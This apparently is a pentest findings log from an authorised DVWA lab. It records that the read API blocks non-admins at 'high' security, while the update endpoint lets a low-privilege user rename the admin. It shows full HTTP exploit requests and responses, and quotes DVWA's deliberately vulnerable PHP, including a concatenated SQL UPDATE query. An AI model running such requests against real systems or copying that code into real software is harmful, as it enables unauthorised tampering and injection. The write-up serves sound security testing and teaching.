# Findings Log — DVWA Authorisation Bypass, Security: High

- Target: DVWA (XAMPP) at http://[REDACTED_INTERNAL_IP]/dvwa/
- Scope: owner-authorized lab engagement (owner's own environment)
- Module: Authorisation Bypass
- Security level: high
- Date: 2026-08-18
- Methodology: scope -> recon -> enumeration -> vuln analysis -> exploitation -> evidence -> report
- Traffic routing: all HTTP via Burp proxy (host 127.0.0.1:8080, Kali [REDACTED_INTERNAL_IP]:8080)

---

## F-001 — Read API correctly denies a non-admin user at HIGH
- Phase: enumeration
- Status: confirmed
- Severity: info
- Target/endpoint: http://[REDACTED_INTERNAL_IP]/dvwa/vulnerabilities/authbypass/get_user_data.php
- Timestamp: 2026-08-18T11:02:28Z
- Description: The HIGH level closes the read-side JSON endpoint for non-admin users.
- Evidence:
  - Command: gordonb authenticated through Kali curl via Burp, security set to high, then GET `/dvwa/vulnerabilities/authbypass/get_user_data.php?proof=abhighdeny20260818`
  - Output: `{"result":"fail","error":"Access denied"}`
  - Request/Response:

```http
GET /dvwa/vulnerabilities/authbypass/get_user_data.php?proof=abhighdeny20260818 HTTP/1.1
Host: [REDACTED_INTERNAL_IP]
User-Agent: curl/8.20.0
Accept: */*
Cookie: PHPSESSID=naodqna4e6q87jgsr5av3luaso; security=high
Connection: keep-alive
```

```http
HTTP/1.1 200 OK
Content-Type: text/html; charset=UTF-8
...
{"result":"fail","error":"Access denied"}
```
- Impact: Positive control showing the GET data API was hardened.
- Remediation: n/a
- Relevant code (defensive path):

```php
if ((dvwaSecurityLevelGet() == "high" || dvwaSecurityLevelGet() == "impossible") && dvwaCurrentUser() != "admin") {
	print json_encode (array ("result" => "fail", "error" => "Access denied"));
	exit;
}
```
- Why it is not vulnerable: The read endpoint now validates the user role before returning data.
- File/path reference: `D:\xampp\htdocs\dvwa\vulnerabilities\authbypass\get_user_data.php`

## F-002 — Write API still lacks authorisation and lets a non-admin modify admin data
- Phase: exploitation
- Status: confirmed
- Severity: high
- Target/endpoint: http://[REDACTED_INTERNAL_IP]/dvwa/vulnerabilities/authbypass/change_user_details.php
- Timestamp: 2026-08-18T11:02:28Z
- Description: Although HIGH protects the page and the read API, the JSON update endpoint still accepts unauthorised POST requests from a low-privilege session. Using `gordonb`, I changed user 1's first and last name to `AIPWN AuthBypass`, then verified the change via an admin-only read call.
- Evidence:
  - Command: gordonb authenticated through Kali curl via Burp, security set to high, then POST JSON to `/dvwa/vulnerabilities/authbypass/change_user_details.php?proof=abhighpost20260818`; verify via admin GET `/dvwa/vulnerabilities/authbypass/get_user_data.php?proof=abhighverify20260818`
  - Output: write returned `{"result":"ok"}`; verification showed `{"user_id":"1","first_name":"AIPWN","surname":"AuthBypass"}`
  - Request/Response:

```http
POST /dvwa/vulnerabilities/authbypass/change_user_details.php?proof=abhighpost20260818 HTTP/1.1
Host: [REDACTED_INTERNAL_IP]
User-Agent: curl/8.20.0
Accept: */*
Cookie: PHPSESSID=naodqna4e6q87jgsr5av3luaso; security=high
Content-Type: application/json
Content-Length: 52
Connection: keep-alive

{"id":1,"first_name":"AIPWN","surname":"AuthBypass"}
```

```http
HTTP/1.1 200 OK
Content-Type: text/html; charset=UTF-8
...
{"result":"ok"}
```

Verification request
```http
GET /dvwa/vulnerabilities/authbypass/get_user_data.php?proof=abhighverify20260818 HTTP/1.1
Host: [REDACTED_INTERNAL_IP]
Cookie: PHPSESSID=l0nptnmvnc8c62l5h4qsb4kimi; security=high
```

Verification response
```http
HTTP/1.1 200 OK
...
[{"user_id":"1","first_name":"AIPWN","surname":"AuthBypass"}, ...]
```
- Impact: Any authenticated non-admin user can tamper with privileged account data despite the visible admin UI and read API being protected.
- Remediation: Enforce role checks on every mutating backend endpoint and validate that the caller is authorised to update the requested record.
- Vulnerable code:

```php
// vulnerabilities/authbypass/source/high.php
if (dvwaCurrentUser() != "admin") {
	print "Unauthorised";
	http_response_code(403);
	exit;
}
```
```php
// vulnerabilities/authbypass/change_user_details.php
if (dvwaSecurityLevelGet() == "impossible" && dvwaCurrentUser() != "admin") {
	print json_encode (array ("result" => "fail", "error" => "Access denied"));
	exit;
}
...
$query = "UPDATE users SET first_name = '" . $data->first_name . "', last_name = '" .  $data->surname . "' where user_id = " . $data->id . "";
```
- Why it is vulnerable: The page and read endpoint enforce admin access, but the write endpoint only blocks non-admins at IMPOSSIBLE. At HIGH it processes arbitrary JSON updates from any authenticated user.
- File/path reference: `D:\xampp\htdocs\dvwa\vulnerabilities\authbypass\source\high.php`; `D:\xampp\htdocs\dvwa\vulnerabilities\authbypass\change_user_details.php`
